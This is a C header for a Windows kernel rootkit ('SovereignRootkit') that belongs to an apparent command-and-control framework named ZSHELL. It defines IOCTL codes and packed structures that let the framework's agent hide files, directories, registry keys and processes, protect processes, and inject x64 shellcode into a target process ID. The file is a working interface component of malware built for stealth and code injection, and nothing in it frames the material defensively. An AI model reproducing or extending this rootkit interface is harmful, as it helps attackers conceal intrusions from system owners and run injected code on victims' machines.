/*
 * public.h — shared contract between driver/rootkit/rootkit.c and the agent's
 * rootkit_control_windows.go. Keep the two in sync; the agent hard-codes the
 * same IOCTL codes and struct layouts.
 *
 * The rootkit driver is an operator-supplied kernel component built outside
 * the Go build (see driver/rootkit/README.md). Nothing in this directory is
 * compiled into the agent or the teamserver.
 */
#ifndef ZSHELL_ROOTKIT_PUBLIC_H
#define ZSHELL_ROOTKIT_PUBLIC_H

#ifdef __cplusplus
extern "C" {
#endif

#define RK_DEVICE_NAME L"\\Device\\SovereignRootkit"
#define RK_DOS_DEVICE_NAME L"\\DosDevices\\SovereignRootkit"
#define RK_SERVICE_NAME L"SovereignRootkit"
#define RK_DRIVER_VERSION 0x00010000u

/* IOCTLs: CTL_CODE(FILE_DEVICE_UNKNOWN=0x22, function=0x900+n, METHOD_BUFFERED=0, FILE_ANY_ACCESS=0) */
#define RK_IOCTL_STATUS  0x222400u /* out: RK_STATUS_RESPONSE */
#define RK_IOCTL_HIDE    0x222404u /* in : RK_HIDE_REQUEST */
#define RK_IOCTL_PROTECT 0x222408u /* in : RK_PROTECT_REQUEST */
#define RK_IOCTL_INJECT  0x22240Cu /* in : RK_INJECT_REQUEST + shellcode bytes */
#define RK_IOCTL_CLEAR   0x222410u /* out: 4-byte status; clears every list */

/* RK_HIDE_REQUEST.Kind values */
#define RK_KIND_FILE     1u
#define RK_KIND_DIR      2u
#define RK_KIND_REGKEY   3u
#define RK_KIND_REGVALUE 4u
#define RK_KIND_PROCESS  5u

#define RK_MAX_TARGET_CHARS 512u
#define RK_MAX_NAME_CHARS   260u
#define RK_MAX_SHELLCODE    65536u /* bytes */

/* Status flags */
#define RK_FLAG_FILTER_ACTIVE     0x00000001u
#define RK_FLAG_REG_CALLBACK      0x00000002u
#define RK_FLAG_PROCESS_CALLBACK  0x00000004u
#define RK_FLAG_PROTECT_ENABLED   0x00000008u

#pragma pack(push, 1)

typedef struct _RK_STATUS_RESPONSE {
    unsigned int Version;
    unsigned int HideFileCount;
    unsigned int HideRegCount;
    unsigned int HideProcessCount;
    unsigned int ProtectCount;
    unsigned int Flags;
    unsigned int ActiveSessions;
    unsigned int Reserved;
} RK_STATUS_RESPONSE;

typedef struct _RK_HIDE_REQUEST {
    unsigned int Kind;
    unsigned int Remove;       /* 0 = add, 1 = remove */
    unsigned int TargetLength; /* WCHAR count, without NUL */
    unsigned short Target[RK_MAX_TARGET_CHARS + 1];
} RK_HIDE_REQUEST;

typedef struct _RK_PROTECT_REQUEST {
    unsigned int Remove;
    unsigned int NameLength;
    unsigned short Name[RK_MAX_NAME_CHARS];
} RK_PROTECT_REQUEST;

typedef struct _RK_INJECT_REQUEST {
    unsigned int Pid;
    unsigned int ShellcodeSize;
    /* followed by ShellcodeSize bytes of x64 shellcode */
} RK_INJECT_REQUEST;

#pragma pack(pop)

#ifdef __cplusplus
}
#endif

#endif /* ZSHELL_ROOTKIT_PUBLIC_H */
